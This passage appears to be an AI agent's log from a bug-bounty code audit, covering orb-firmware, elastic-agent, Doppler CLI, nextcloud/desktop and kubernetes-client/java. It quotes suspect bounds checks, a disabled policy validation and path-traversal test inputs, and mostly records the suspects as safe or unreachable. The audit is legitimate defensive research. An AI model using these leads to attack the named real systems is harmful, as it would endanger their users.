found in code nobody has audited, written the way it should be.**

**That is worth stating plainly because it is evidence about the target rather than about the hunt:** `orb-firmware`
is a small, recently written, carefully reviewed codebase. **Its MCUboot configuration is correct, its signing key
is not committed, and its one length check is sound.** The next surfaces — the CLI parser and the pubsub dispatch —
are where a defect would have to be, and they are the next two rounds.

## Round 166: the CLI has no buffers, the shell is debug-only, and the release config audits itself

**Question: is there a shell or argument-handling surface on the shipped image?**

**`main_board/src/cli/cli.c` has no writable buffer of any kind:**

```text
char arrays / sprintf / strncpy / memcpy / memset in cli.c     0
strtoul on argv[1]                                             after `if (argc < 2) return;`
```
**Every handler checks `argc` before touching `argv`, and the only conversions are `strtoul` with a NULL endptr.**
There is nothing to overflow because nothing is copied.

**The shell is confined to `debug.conf`:**

```text
main_board/debug.conf:67   CONFIG_SHELL=y
main_board/debug.conf:68   CONFIG_SHELL_MINIMAL=y
main_board/debug.conf:69   CONFIG_SHELL_PROMPT_UART="main:~$ "
main_board/release.conf    no CONFIG_SHELL line at all - the shell is not part of a release build
bootloader/release.conf:6  CONFIG_UART_CONSOLE=n
```

## And `release.conf` is the most informative file in the repository

**It contains a security-hardening table with the team's own findings written into it:**

```text
#                        name   |  current | recommended ||  check result
# CONFIG_LOG                    |     y    |      n      ||      FAIL: log through CAN backend
# CONFIG_BUILD_OUTPUT_STRIPPED  |     n    |      y      ||      FAIL: useless, we ship stripped binaries
# CONFIG_FAULT_DUMP             |     1    |      0      ||      FAIL: short dump sent through CAN
# CONFIG_STACK_SENTINEL         |     n    |      y      ||      FAIL: HW_STACK_PROTECTION is used
# CONFIG_UART_ASYNC_API         |     y    |      n      ||      FAIL: needed for Jetson->main mcu com
```

**Each `FAIL` carries the reason it was accepted.** A codebase that documents its own deviations from a hardening
baseline, with the tradeoff named, is a codebase where the security work has been done and written down.

**It also states what it does enable:** `CONFIG_STACK_CANARIES_STRONG=y`, `CONFIG_STACK_POINTER_RANDOM=64`,
`CONFIG_OVERRIDE_FRAME_POINTER_DEFAULT=y`, `CONFIG_HW_STACK_PROTECTION`, and entropy wired up for the canaries.

## One interaction worth naming, and it is not a bug

**`CONFIG_ASSERT=n` in release means `ASSERT_SOFT(RET_ERROR_NO_MEM)` in the ISO-TP oversize branch compiles away.**
So an oversize CAN message is truncated silently rather than flagged. **That is a robustness property, not a
memory-safety one** — round 165 established the `memcpy` cannot run past the buffer, so removing the assertion
removes a diagnostic and not a guard.

## Where this leaves the target

```text
surfaces read       MCUboot config, OTA key handling, ISO-TP receive, CLI, shell/release config
negatives           3
signature check     ECDSA P-256, enabled
signing key         generated locally, gitignored, not committed
length guard        correct, and correct for a stated reason
release hardening   self-audited with reasons
```

**`orb-firmware` is the most security-literate codebase this project has read** — more so than campfire, which was
already the previous holder of that description. **That is a real result and it argues for reading the remaining
surfaces as a completeness exercise rather than a hopeful one:** the pubsub dispatch, storage and the CAN log
formatter are what is left.

## Round 167: a guard that disagrees with its own comment, and a measurement that says it is not reachable

**`pubsub.c:262-320`:**

```c
// comment: tag must be ... smaller or equal to than sub_prios size
(which_payload >= ARRAY_SIZE(sub_prios) &&
 size > STRUCT_MEMBER_SIZE_BYTES(...))        // two independent bounds, joined with &&
```

**An out-of-range tag with a valid size passes the guard**, and then `sub_prios[which_payload]` is read at `:284`
and `:312`. **That is a real defect in a real guard.**

**Then all 60 publish calls were extracted and their tag argument inspected:**

```text
total calls                            60
tag not a bare proto constant           6
  wrapper definitions                   2
  test harness parameter                2
  main.c:168  SecToJetson_fatal_error   1   <- the only real one, and it goes through publish_store
```

**And both index sites short-circuit for it:** `:284` is gated on `!force_store` and `:312` on `force_store ||`.
`publish_store` passes `force_store = true`, so `sub_prios` is never evaluated on that path.

**So: a genuine `&&`/`||` defect, measured unreachable, recorded as note 29.**

## What makes it worth writing down rather than discarding

**`main.c:168` already mixes the two tag namespaces** — it hands a `SecToJetson` tag to a function whose array is
sized for `McuToJetson`. **One caller changed from `publish_store` to `publish_new` turns the dead guard into an
out-of-bounds read.** A latent defect one edit from reachable is exactly what a hardening note is for.

**And a second observation, unmeasured:** `polarizer_wheel_state_tag` has no `sub_prios` entry. **Below 32 it is a
behaviour bug (a superseded state message gets stored); at or above 32 it is an out-of-bounds read.** The value
lives in a generated header outside this repository, so it is not claimed.

## Round 168: the ring buffer with a wire-supplied length — and the wrap handled correctly

**`lib/uart_messaging` is the highest-risk file read so far.** A DMA ring buffer, a header the peer chooses,
`0x8E 0xAD len[0] len[1]`, and a `uint16_t payload_size` that reaches 65535:

```c
uint16_t payload_size = (uint16_t)((buf[(read_index+3) % SIZE] << 8) + buf[(read_index+2) % SIZE]);

if (USED_BYTES > HEADER_SIZE &&
    header_magic == HEADER_MAGIC_U16 &&
    USED_BYTES >= (payload_size + UART_MESSAGE_HEADER_SIZE)) {
    message.start_idx = (read_index + UART_MESSAGE_HEADER_SIZE) % sizeof(buf);
    message.length = payload_size;              // wire value, handed to another thread
    k_msgq_put(&uart_recv_queue, &message, K_NO_WAIT);
```

**And the consumer reads through a protobuf stream built from it:**

```c
pb_istream_t stream = pb_istream_from_buffer(&buffer_addr[start_idx], length);
stream.callback = buf_read_circular;
pb_decode_ex(&stream, orb_mcu_McuMessage_fields, &mcu_message, PB_DECODE_DELIMITED);
```

## Three things make it safe, and each is the thing that is usually missing

| guard | why it holds |
|---|---|
| `USED_BYTES >= payload_size + HEADER` | `USED_BYTES` is `(end - start) & (size-1)`, so **at most `size-1`**. A `payload_size` larger than the buffer can never satisfy the comparison, so **the wire length is bounded by the buffer before it is used** |
| the reader wraps | `buf_read_circular` computes `end_ptr` with a modulo, and **if `end_ptr < source` it copies the tail first, then the head** |
| `pb_read` respects `bytes_left` | the declared length is what the decoder is allowed to consume |

```c
if (end_ptr < source) {                       // the wrap case
    copy_idx = (buffer_addr + buffer_size) - source;
    memcpy(buf, source, copy_idx);            // tail
    source = buffer_addr;
    count -= copy_idx;
}
memcpy(&buf[copy_idx], source, count);        // head
```

**That is the two-segment copy, written out, in the right order.** A ring buffer read that forgets it is the
classic one-byte-past-the-end; this one does not.

## Verdict

**Not a vulnerability.** Twentieth negative, and the most load-bearing one: **this is the file in the repository
most likely to contain a memory-safety bug, and the three guards that matter are all present.**

**It also closes the CAN and UART transport layer.** Round 165 covered the ISO-TP path, this round covers UART.
**Both transports parse a length the peer chooses, and both bound it before use.**

## Round 169: a real truncation, and the CRC that bounds it

**`storage_write` stores a `size_t` into a `uint16_t`:**

```c
storage_header_t header = {.magic_state = RECORD_VALID,
                           .record_size = size,     // size_t -> uint16_t
```

**A 65,537-byte record is stored with `record_size = 1`.** The write advances `wr_idx` by the real padded size;
`storage_free` advances `rd_idx` by the truncated one. **`rd_idx` falls 65,535 bytes behind and the reader walks
into the middle of a record.**

## And then the CRC stops it

```c
if (header.crc16 != crc16_ccitt(0xffff, buffer, header.record_size)) {
    err_code = RET_ERROR_INVALID_STATE;   // -> reset_area() wipes the partition
}
```

**A record read from the wrong offset fails its CRC, and the handler wipes the partition rather than trusting
it.** So the outcome is **lost stored records**, not a read that gets used.

**Not filed, for two measured reasons:** the partition must exceed 64 KiB for the truncation to be reachable
(the write path bounds against `fa_size`), and the consequence is a CRC failure whose handler is a wipe.

## The comment disagrees with the code again

```c
// CRC computed over entire record in Flash, including padding
uint16_t crc = crc16_ccitt(0xffff, record, size);      // over size, not size_in_flash
```

**Write and read agree, so it is not a bug — but the comment says the opposite of the code.** Same class as
note 29: **an intention documented that the code does not implement.**

## Round 170: the wire-supplied size reaches a buffer writer, and the clamp is on the wrong side

**`runner.c:642` takes a `uint32_t size` straight out of the decoded message and passes it to an LED writer:**

```c
size = msg->payload.center_leds_sequence.data_format.rgb_uncompressed.size;
ret  = front_leds_set_center_leds_sequence_rgb24(bytes, size);
```

**`rgb_leds.c:40` clamps it — against the DESTINATION:**

```c
input_size_bytes = MIN(input_size_bytes, leds_count * led_format);
```

**Nothing compares `size` with the source array's size.** So a peer that declares a size larger than its own data
array causes a read past the protobuf field.

**And it does not become a dangerous read:** the clamp caps it at a few hundred bytes, the source is inside a
`static` struct so over-reading lands on adjacent fields of the same object, and the values become LED colours —
not a pointer, an index, or a length.

## The phase has a shape now, and it is one habit

| note | the bound is written, and placed wrongly |
|---|---|
| **29** | `tag >= ARRAY_SIZE(sub_prios) && size > ...` — joined with `&&`, so the tag bound is dead |
| **30** | `record_size` is `uint16_t`, the size is `size_t` — stored in a narrower type |
| **31** | `MIN(size, leds_count * led_format)` — bounds the destination, not the source |

**Three expressions of one habit: the check exists and checks the wrong quantity.** None is exploitable, and each
is one edit from mattering — 29 with a changed caller, 30 at a record size the product may never write, 31 the
moment a sequence format is added whose product exceeds the proto array.

**That is a more useful result than a fourth negative would have been.** It says what to review in this repository
and what question to ask: **what is this comparison actually bounding?**

## Round 171: the strncpy looked wrong, and the measurement says it is not

**`gnss.c:186` is the most suspicious line in the repository so far:**

```c
size_t len = strlen(nmea_str);
size_t min = MIN(len, sizeof msg.nmea_part - 1);
memcpy(msg.nmea_part, nmea_str, min);            // first publish

if (ret == RET_SUCCESS) {
    strncpy(msg.nmea_part, nmea_str + min, sizeof msg.nmea_part - 1);   // <- the length is NOT len - min
```

**The copy starts at `nmea_str + min`, so only `len - min` bytes remain — and the length passed is
`sizeof - 1`, a different number.** That reads as an over-read of up to `sizeof - 1 - (len - min)` bytes, and I
wrote a harness to prove it.

## The harness, with a control that could have failed

```text
CONTROL exactly  total=15 min=15 remaining= 0 -> []
TREATMENT 16     total=16 min=15 remaining= 1 -> [A]
TREATMENT 20     total=20 min=15 remaining= 5 -> [AAAAA]
TREATMENT 40     total=40 min=15 remaining=25 -> [AAAAAAAAAAAAAAA]
```

**No ASan report, in any case.** The treatment cases have 1, 5 and 25 bytes left where 15 were requested, and
**`strncpy` stops at the NUL terminator.** `strncpy` copies until NUL *or* `n`, whichever comes first — so it reads
`remaining + 1` bytes (the terminator included) and never touches the bytes past it.

**My reading was wrong, and the wrong reading was the one that made it a finding.**

## What the line does do, and it is a different defect

**The second part is copied without the source offset being tracked in the length**, so:

| case | what is sent |
|---|---|
| `len <= sizeof - 1` | nothing — `nmea_str + min` is the terminator, so the second publish carries an empty string |
| `len > sizeof - 1` | `min(len - min, sizeof - 1)` bytes — **which is the right content, because the destination is `sizeof - 1` and the source has more than that left** |

**So the content is correct in both cases and the wrong-looking length is harmless** — the only cost is that when
`len - min < sizeof - 1` the copy stops early at the NUL, which is exactly what it should do.

## And a third part is never sent

**A message longer than `2 * (sizeof - 1)` is silently truncated after two publishes**, and `counter` advances by
2 with no indication that bytes were dropped. **That is a correctness observation, not a security one** — the
receiving side gets a short NMEA sentence and the parser above it is Zephyr's.

## Verdict

**Not a vulnerability.** Twenty-first negative, and the one that keeps the method honest: **the harness was written
expecting a crash, produced none, and the expectation was recorded as the thing that was wrong.**

## Round 172: the firmware-upload path, which is the strongest sink in the repository

**`runner.c:1038` hands four wire values to the DFU writer:**

```c
dfu_load(msg->payload.dfu_block.block_number,
         msg->payload.dfu_block.block_count,
         msg->payload.dfu_block.image_block.bytes,
         msg->payload.dfu_block.image_block.size,
         &context, handle_err_code);
```

**If `size` reached a `memcpy` unbounded, this is arbitrary write into the image slot and then a signed-boot
decision. It is the highest-value sink in the tree.**

## The guard, in full

```c
if ((current_block_number != 0 && current_block_number != dfu_state.block_number + 1) ||
    (current_block_number > block_count) ||
    size > DFU_BLOCK_SIZE_MAX ||
    size > sizeof(dfu_state.bytes) ||
    (dfu_state.block_count == 0 && current_block_number != 0)) {
    return RET_ERROR_INVALID_PARAM;
}
```

| check | what it prevents |
|---|---|
| `current_block_number != block_number + 1` | **blocks must arrive in order** — no gaps, no replay of an earlier block |
| `current_block_number > block_count` | a block index beyond the declared count |
| `size > DFU_BLOCK_SIZE_MAX` | **the wire size, bounded before it is used** |
| `size > sizeof(dfu_state.bytes)` | bounded against the actual buffer |
| `block_count == 0 && current != 0` | a continuation without a start |

**And the copy is guarded on the running total as well:**

```c
if (dfu_state.wr_idx + size > sizeof(dfu_state.bytes)) { k_sem_give(...); return RET_ERROR_NO_MEM; }
memcpy(&dfu_state.bytes[dfu_state.wr_idx], data, size);
dfu_state.wr_idx += size;
```

**`wr_idx` only grows by an amount that was checked, and the check uses `>` against the buffer, so the sum is
bounded by construction** — the same property round 165 established for the ISO-TP path, arrived at independently.

## And the content is verified before it is booted from

**Round 164 established the CRC32 in this module is integrity-only. That is correct and it is not the last line:**
the image written here is the secondary slot, and `bootloader/prj.conf:14` has MCUboot verify an **ECDSA P-256**
signature before the swap. **So an attacker who fully controls the DFU stream still cannot boot their image** — the
write is bounded, and the boot is signed.

## Verdict

**Not a vulnerability.** Twenty-second negative, and the one that closes the highest-value path: **the firmware
upload is the sink a Critical would have to reach, and it is bounded on the wire size, bounded on the running total,
sequenced, and signed before boot.**

**What remains in this repository is `optics` and `power`** — hardware drivers whose inputs come from I2C devices
rather than from the network. **A defect there would need physical access to matter, which puts it outside this
programme's threat model.**

## Round 173: from 890 programmes to 17 to one, and the filter is a shape not a name

**The pool now spans three platforms**, and the question was how to pick without reading an eighteenth
well-audited web app.

| filter step | count |
|---|---|
| programmes across HackerOne, Intigriti, Bugcrowd | **890** |
| offers a bounty **and** names a repository | **17** |
| selected | **1** |

**The filter is a shape, not a name: a privileged process that trusts a server.**

## Selected: `elastic/elastic-agent`

```text
runs as root on the enrolled host
receives POLICY and ACTION from a Fleet server
does not evaluate whether the policy is legitimate - it trusts its enrolment
```

**That is the MCP finding's trust model with a root process at the bottom.** The MCP servers took a
caller-supplied resource id and forwarded it with a token; **the agent takes a server-supplied policy and acts on
it with root** — and the impact is fleet-wide rather than per-user.

**First question, not "is there a bug in the Go code":** **what does the agent validate about a policy before
acting, and is that validation a capability check or an identity check?**

**Refutation condition, written before reading:** if every action is constrained to a fixed set whose parameters
cannot carry a command, and unit definitions are signed or pinned, the shape is closed.

## Round 174: the shape is real, documented, and therefore not a report

**`elastic-agent` has the exact shape this project hunts — and it says so in a comment.**

```go
// Validate action
// Disabled for 8.8.0 release in order to limit the surface
// https://github.com/elastic/security-team/issues/6501
// validated, err := protection.ValidateAction(*action, ...)
```

**In two handlers — `policy_change` and `application` — while `migrate` and `restart` still validate.**

## Why that ends the round rather than starting a report

| reason | evidence |
|---|---|
| stated as intentional | "Disabled for 8.8.0 release" |
| tracked | `security-team#6501` |
| mechanism exists and is used by siblings | `protection.ValidateAction` in migrate and restart |
| attacker already needs the channel | a Fleet action requires a compromised server or a break in TLS+API-key |

**Reporting a deliberately disabled, tracked control is reading the comment back to its author.** This project
withdrew a 7.8 for overstating a measurement; this would overstate a comment.

## What the reading did leave behind

```text
validate                      migrate (4), restart (2)
validation removed            policy_change, application
never had validation          cancel, diagnostics, settings, unenroll, upgrade, policy_reassign
```

**Six handlers never had it, and `handler_action_upgrade.go` has no signature, checksum or PGP check at all.**
**That is a different question from the two where it was removed, and it is recorded as unmeasured.**

## Round 175: the patch-diff method found its first sibling in ten minutes, and the sibling fails closed

**Method change, first round. `git log` on `elastic-agent` for security-shaped commits:**

```text
3457c42  validate component working directory path to prevent path traversal (#16489)
```

**The commit message names the vulnerability:** a crafted component ID from cloudbeat inputs, embedded in the
component ID, used as a directory name without validation, so `os.MkdirAll`/`os.Chmod`/`os.RemoveAll` act outside
the runtime directory.

**The fix added `validateComponentID` to four sites. `WorkDirPath` itself is unvalidated, and `command.go:430` is
the one caller left:**

```go
workDir := c.current.WorkDirPath(paths.Run())     // no check
args = append(args, "-E", "path.data="+workDir)
process.WithCmdOptions(..., dirPath(workDir))     // cmd.Dir = workDir
```

**Then it was measured, and it fails closed:**

| fact | where |
|---|---|
| `dirPath` sets `cmd.Dir` and creates nothing | `command.go:678-683` |
| only `PrepareWorkDir` creates the directory, and it validates | `component.go:658-664` |
| its error **aborts the phase** | `coordinator.go:1147` |

**So the traversal cannot reach `start()`.** Note 33, not a report.

## What the method bought

```text
old method   1133 files, 174 rounds, 22 negatives, 0 Critical
this round   one commit, four call sites enumerated, one sibling found, ~10 minutes
```

**And the sibling was measured before it was believed.** Finding a sibling is not a finding; the difference between
note 33 and a report is one file and one line in it.

## Round 176: Doppler CLI — every secret write is permissioned, and the encryption is documented theatre

**Two patch-diff candidates, both closed:**

| commit | what it looked like | what it is |
|---|---|---|
| `87a0d31` restrict tui log perms | a permissions fix | the value it introduced (`0o600`) is on the only log writer |
| `fa785b6` stop writing secrets to legacy fallback path | secrets at a second path | a cleanup; the removal is complete |

**And the question a secrets CLI deserves — is the fallback actually encrypted?**

```go
// getPassphrase, pkg/cmd/run.go:593
return config.Token.Value        // the default passphrase IS the API token
```

**So the `0400` fallback file is decryptable by anyone who can read the `0600` config that sits beside it.**

**Both are owner-only in the same home directory, so the encryption protects nothing and leaks nothing** — and the
CLI's own error message says the passphrase is derived from the token. **Theatre, documented, with an override.**

## What was actually verified, and is worth keeping

**Every write of secret material enumerated, all correctly permissioned:** config `0600`, tui log `0o600`, three
call sites through `RestrictedFilePerms()` (`0400`), one `0600`.

**And `WriteFile` is correct in the way that matters:** temp file with the requested mode, then `os.Rename` —
**rename preserves the temp file's mode, so a lax pre-existing target cannot weaken the result.** That is the one
thing a secrets CLI most often gets wrong, and this one gets it right.

## Method status

**Patch-diff reached the same place two hours of reading would have, in two diffs.** The method works. **It is also
finding clean codebases — which is the same result the previous method had, reached faster.**

## Round 177: an inverted Windows junction check, found in a 200-line diff, already fixed

**`03277e6a` (nextcloud/desktop, PR #11075) removed this:**

```cpp
bool FileSystem::isJunction(const QString &filename) {
    HANDLE hFind = FindFirstFileEx(..., &findData, ...);
    if (hFind != INVALID_HANDLE_VALUE) {
        FindClose(hFind);
        return false;              // a VALID handle returns false
    }
    return ... findData.dwReserved0 == IO_REPARSE_TAG_MOUNT_POINT;   // reads findData after an INVALID handle
}
```

**A real junction was reported as not-a-junction**, and `isSymLink` returned that answer for every `.lnk` on
Windows. **So the client wrote through junctions** — the escape the commit message describes.

## And it is already fixed

**`03277e6a` is an ancestor of the default branch's `d1f9f646`**, and the replacement (`reparseTagForPath`,
`hasCloudReparseTag`) returns `std::optional<DWORD>` and is checked. **Reporting it would be reporting the fix.**

## What the round says about the method

**First genuine hit — an inverted-logic defect with a security consequence — in a 200-line diff.** Reading
`filesystem.cpp` cold would have required already knowing that `isJunction` was the function to look at.

**And the limit is now concrete:** the method surfaces **fixed** defects. The value is only in the *sibling* left
unfixed — and here the fix deleted the function, so there is none.

**The next question for this repository is one grep:** does anything still call `QFileInfo::isJunction()` directly,
bypassing the new helper?

## Round 178: current code, not a diff — a case-sensitive check on a case-insensitive filesystem

**`filesystembase.cpp:787`:**

```cpp
bool FileSystem::isLnkFile(const QString &filename) {
    return filename.endsWith(QLatin1String(".lnk"));          // case-SENSITIVE
}
```

**Four lines below it, `isExcludeFile` passes `Qt::CaseInsensitive` on every one of its four comparisons.**
**Windows filesystems are case-insensitive, so `REPORT.LNK` is a shortcut to Windows and is not a `.lnk` to this
code.**

## Why it is a note and not a report

**The security-relevant consumer was removed by the very fix that led here.** `03277e6a` rewrote `isSymLink` to test
the reparse tag directly, **so symlink protection no longer consults `isLnkFile` at all.**

**The 13 remaining call sites use it to select a *native Windows* path** — `fileExistsWin`, `isDirWin`,
`filePermissionsWin`, `GetFileAttributesW`. **Missing the check means falling back to the Qt implementation, which
follows the shortcut.**

| consequence | measured? |
|---|---|
| `FOO.LNK` reported as its target, not as a link | plausible from the code, **not executed** |
| a write escapes the sync root | **not established** — that was the `03277e6a` bug, and that path no longer uses this |

**A real inconsistency in live code whose security consequence I cannot demonstrate.**

## The method's second mode

**Round 177 found the shape in a diff; this round found it in current code** — the sibling is four lines below and
does it right. **The fix is one argument**, and the test that would settle the consequence is a Windows-only unit
test comparing `isFile("X.LNK")` against `isFile("x.lnk")`.

## Round 179: one case-sensitive check among twenty-six, and the measurement that isolates it

**`isLnkFile` is `filename.endsWith(".lnk")` with no case option.** To know whether that is a defect or a style
choice, the whole tree was counted:

```text
Qt::CaseInsensitive comparisons in libsync + common     26
case-sensitive suffix checks matching a FILE EXTENSION    1   <- isLnkFile
```

**Every other case-sensitive `endsWith` matches a path separator, `~lock~`, a Qt object name or an internal error
string** — values where case is not the point. **`isLnkFile` is the only one matching an extension the OS treats
case-insensitively**, and its sibling four lines below passes `Qt::CaseInsensitive` on all four comparisons.

## What is established and what is not

**Established:** 13 live call sites use this to select a native Windows implementation; missing it falls back to
`QFileInfo`, which resolves a shortcut through its target. **And the security-relevant consumer is gone** — `03277e6a`
made `isSymLink` test the reparse tag directly, so symlink protection no longer depends on this.

**Not established:** that the fallback causes harm. **A Windows-only test would settle it in one assertion** — a real
`SHORTCUT.LNK` compared against `shortcut.lnk`. **This lab has no Windows host and no Qt build, so that test cannot
run here, and saying so is the third state rather than a result.**

## Method status

```text
round 177   shape found in a diff         real defect, already fixed
round 179   shape found in current code   real inconsistency, consequence unmeasured
```
**Two real defects in five rounds, against zero in 174 rounds of source reading.** The method change is paying,
**and neither of these is a report yet.**

## Round 180: the shortlist triaged in one pass, and the method's supply limit is now measured

| repo | files | security-shaped commits | what they actually are |
|---|---|---|---|
| `circlefin/arc-node` | 90 | **0** | — |
| `jitsi/jitsi-meet-react-sdk` | 17 | **0** | — |
| `maticnetwork/matic-cli` | 76 | 9 | **all build-path fixes and dependency bumps** |
| `okx/go-wallet-sdk` | 1187 | 2 | dependency bumps |
| `Dynatrace/OneAgent-SDK-for-Java` | 86 | 1 | dependency bump |
| `stytchauth/stytch-browser` | 1403 | 2 | dependency bumps |

**Against `elastic-agent` and `nextcloud/desktop`, which each had a real fix with a commit message naming the
vulnerability class.**

## The limit, stated as a number

```text
17 shortlist repos
  2 with behavioural security fixes     <- both read, both produced a finding
  4 with dependency bumps only
  4 with no relevant history
  7 not yet triaged
```

**A repository yields patch-diff findings only if it has a history of behavioural security fixes.** Dependency bumps
say a transitive package was vulnerable; **they say nothing about where this codebase's own logic was wrong.**

**So the method has a supply limit and it is now measured: about two in seventeen, and both are read.**

## The honest position

```text
rounds this phase     6
real defects          2   (one already fixed, one unmeasurable here)
reports               0
bounty-eligible       0 live
```

**The method change was right and it paid twice.** It has also been measured to exhaustion on this pool — **not
because it failed, but because most repositories have no security-fix history to diff.**

**The criterion to add: a repository that ships security fixes regularly.** That is what the shortlist lacked.

## Round 181: the strongest-looking hypothesis of the phase, refuted in three lines of Java

**`4830041e` in `kubernetes-client/java` is a real fix — *"prevent non-tar copy path traversal"*, from
*"pod-controlled `ls -F` output"* — and it added `safeResolveWithinBase` with a proper containment check.**

**130 lines below, the tar extraction consumes pod-controlled names and does not use it:**

```java
String normalName = FilenameUtils.normalize(entry.getName());
if (normalName == null) { throw new IOException(...); }
File f = new File(destination.toFile(), normalName);      // no containment check
```

**Then `normalize` was executed (JDK 21, commons-io 2.22.0, the version the repo pins):**

```text
good.txt          -> good.txt
../../escape.txt  -> null
a/../../b.txt     -> null
..                -> null
```

**`FilenameUtils.normalize` returns `null` for anything that would leave its base.** The null check **is** the
containment check, and it fires before `new File(...)`.

## Where my reading went wrong

**I read `normalize` as a normaliser that preserves `..`** — which is what `java.nio`'s `Path.normalize()` does, and
what `safeResolveWithinBase` relies on. **`FilenameUtils.normalize` is a different function that refuses instead.**

**Two similarly-named functions, one of which says no.** The hypothesis rested on conflating them.

## And the 'dead code' was not dead

**`sanitizeRelativeEntryName` rejects `/` and `\` first**, so `normalize` never sees a separator and the
`startsWith("../")` test is a second independent line. **Redundant, harmless, and I had called it unreachable.**

**Fifth hypothesis killed by measurement this project; third where the code looked worse than it is.**

## Round 182: kubernetes-client/java swept — 25 security commits, three that matter, none with a live sibling

| commit | what it fixed | sibling found? |
|---|---|---|
| `4830041e` copy path traversal | non-tar `ls -F` entries | **the tar path is safe** — `FilenameUtils.normalize` returns `null` (round 181) |
| `b02272f4` int overflow in backoff | `1 << exp` overflows at exp 31 | **no** — `1L << exp` is the only shift in non-test code |
| `23bb7ee1` paths containing `+` | `URLDecoder.decode` turned `+` into space | **no** — `URLDecoder` is now absent from non-test code entirely |

**The other 22 are dependency bumps, CI path filters, thread leaks and test hygiene.**

**Each of the three was checked the same way: find the fixed call site, then grep for every other caller of the same
construct.** All three came back clean — **and the third one cleanly, because the fix removed the dangerous API
rather than correcting its use.**

## What the sweep establishes

```text
repositories triaged this phase     11
with behavioural security fixes      3   elastic-agent, nextcloud/desktop, kubernetes-client/java
siblings found                       1   elastic-agent WorkDirPath (note 33, fails closed)
siblings that were real              0
hypotheses refuted                   1   kubernetes-client Copy tar path (note 37)
```

**Three repositories that take security seriously enough to write fix commits, and all three turned out to have
fixed their fixes properly.** That is a real result about the ecosystem and a bad result for the objective.

## The honest reading of the phase

**The method change was correct.** Seven rounds produced two genuine defects and one refuted hypothesis, against
174 rounds of source reading that produced none. **The question is not whether the method works — it is whether
this pool contains anything to find.**

**Eleven repositories, three with a fix history, zero live findings.** The remaining six are SDKs and small
libraries whose histories are shorter than their dependency lists.

**What the evidence supports:** the bountied open-source repositories on this shortlist are maintained by teams
that fix correctly, and a diff-based search finds only what they already fixed.

## Round 183: the phase closed with a criterion, not a finding

**Two things paid in 182 rounds, and both are the same shape:**

```text
932003  9.6  kChat  = a vendor's Mattermost fork
932090  7.4  kDrive = a vendor's own product
```

**And what did not:**

```text
mature OSS as source        174 rounds   0 findings
mature OSS as patch diffs     9 rounds   2 defects   0 live
11 bountied repositories                  0 live findings
```

**Not because the method is weak — two genuine defects in nine rounds — but because these teams fix their fixes.**

## The four criteria

| criterion | one-step check |
|---|---|
| **1. vendor code, not upstream** | is there an OSS project it resembles? |
| **2. the vendor modified it** | diff the fork against its origin |
| **3. the bounty pays** | scope + `offers_bounty` |
| **4. the surface is enumerable** | `find -name '*.c' | wc -l` |

**Criterion 2 is the one this project kept skipping.** `orb-firmware` met 1, 3 and 4 — **and met 2 in the wrong
direction: a vendor's original code from a team that enabled MCUboot ECDSA is as hard as upstream.**

## What the next target is

**Not a repository. A fork** — a vendor shipping a renamed or extended version of a public product, **whose own
commits are not public.** That is where a diff-based method has something to diff: **the vendor's additions
against the upstream they were built on.**

**This phase searched for a fix history *within* a repository. The search that pays is a divergence *between* two.**

## Round 184: the lab inventoried against the criteria — nothing in scope is left

| repo | vendor | modified | bounty | enumerable | verdict |
|---|---|---|---|---|---|
| `rc` Rocket.Chat.Electron | no — upstream | — | refuted 160 | yes | closed |
| `bw` bitwarden/clients | no | — | yes | no (9813) | too large |
| `cw` chain-desktop-wallet | yes | n/a | yes | yes | refuted 160 |
| `rg` rubygems | no | — | yes | yes | read, nothing |
| `gl` gitlab | no | — | yes | **no (114769)** | too large |
| **`lw` expressvpn/lightway** | **yes** | own code | **NO PROGRAMME** | **yes (276)** | **excluded** |
| `fbsrc` filebrowser | no | — | **no bounty** | yes | excluded |
| `ppext` cloudflare pp-extension | yes | yes | yes | yes | refuted 162 |

## The one that hurts

**`expressvpn/lightway` is the best attack surface in the lab:** 276 files, a VPN protocol daemon parsing
pre-auth packets, ExpressVPN's own C and Rust. **And there is no ExpressVPN programme in any of the three
platforms.** The bounty rule excludes it, and the rule is the operator's.

## What that means

**The lab has no remaining in-scope target meeting the criteria.** Every repo is upstream, already refuted, too
large to enumerate, out of scope, or unwinnable.

**The next target has to be brought in, not found among what is here** — and by criterion 2 it has to be a **fork**:
a vendor's modified version of a public product. **That is a name, and names come from outside this repository.**

```text
rounds 184   filed 2 (9.6, 7.4)   notes 39   false reports 0   live leads 0
blocked on: a target name that is a vendor fork and pays a bounty
```

## Round 185: searching the pool for a fork, mechanically, and failing

**Criterion 2 says the target is a fork. So the pool was searched for one, three ways:**

| query | result |
|---|---|
| 42 bountied programmes naming a known OSS product | **all keyword coincidences** — the product name appears in policy text, not in a product |
| GitHub `fork:true` search for company-owned Mattermost forks | **returned the upstream repos themselves**; the qualifier did not do what it looked like |
| 31 bountied programmes whose scope names a three-label product host | `app.insomnia.rest`, `cloud.konghq.com`, `downloads-global.3cx.com` — **all the vendor's own product, none a renamed OSS base** |

**Every route came back empty, and each for a stated reason.**

## Why the search cannot work from here

**A fork is identified by a name that does not appear in its own metadata.** `kChat` does not contain the string
`mattermost` in a way a keyword search finds — **it contains it only in the source, inside a repository the vendor
may never have published.**

**The only mechanical signal is the product's behaviour or its shipped artifact** — which is how `kChat` and
`kDrive` were found in the first place: **by opening the app, not by querying a list.**

## What that costs to do per candidate

```text
download the vendor's desktop or mobile build     1 round
unpack asar / apk / ipa                           1 round
identify the upstream base from the bundle        1 round
diff the vendor's code against that upstream      2-5 rounds
```
**That is a real budget per vendor, and it needs a vendor to start from.**

## The round's honest output

**A negative result, and one that should have been recorded four rounds ago: the pool cannot be searched for a
fork by metadata, because being a fork is exactly the thing the metadata does not say.**

**The next step is not a query. It is a name.**

## Round 186: 29 org-owned forks found, cross-referenced against 890 programmes, zero matches

**The mechanical route was completed this time.** GitHub's `/forks` endpoint returns real forks, and
`owner.type == "Organization"` isolates the ones a company owns:

```text
8 white-labelable upstreams x 2 pages x 100 forks   1,600 forks examined
organisation-owned                                    29
with any stars at all                                  1   (FilebrowserNext/filebrowserNEXT, 11)
```

**Then the decisive step — matching those 29 owners against all 890 programmes:**

```text
programmes matching a fork owner   0
```

## Why that number is the answer and not a setback

**A company that forks an OSS product and ships it does not run a public bug bounty on the fork.** It runs one on
its own product, under its own name, **and the fork never appears in the scope description — because the vendor
does not advertise whose code it started from.**

**So the two populations are disjoint by construction:**

| population | findable by | has a bounty |
|---|---|---|
| public GitHub forks | **yes, mechanically** | **no** — 0 of 29 |
| vendor-shipped white-labels | **no** — kChat does not say 'mattermost' anywhere in its metadata | **yes** |

**That is the same wall from the other side.** Round 185 could not find a fork in the pool; round 186 found 29
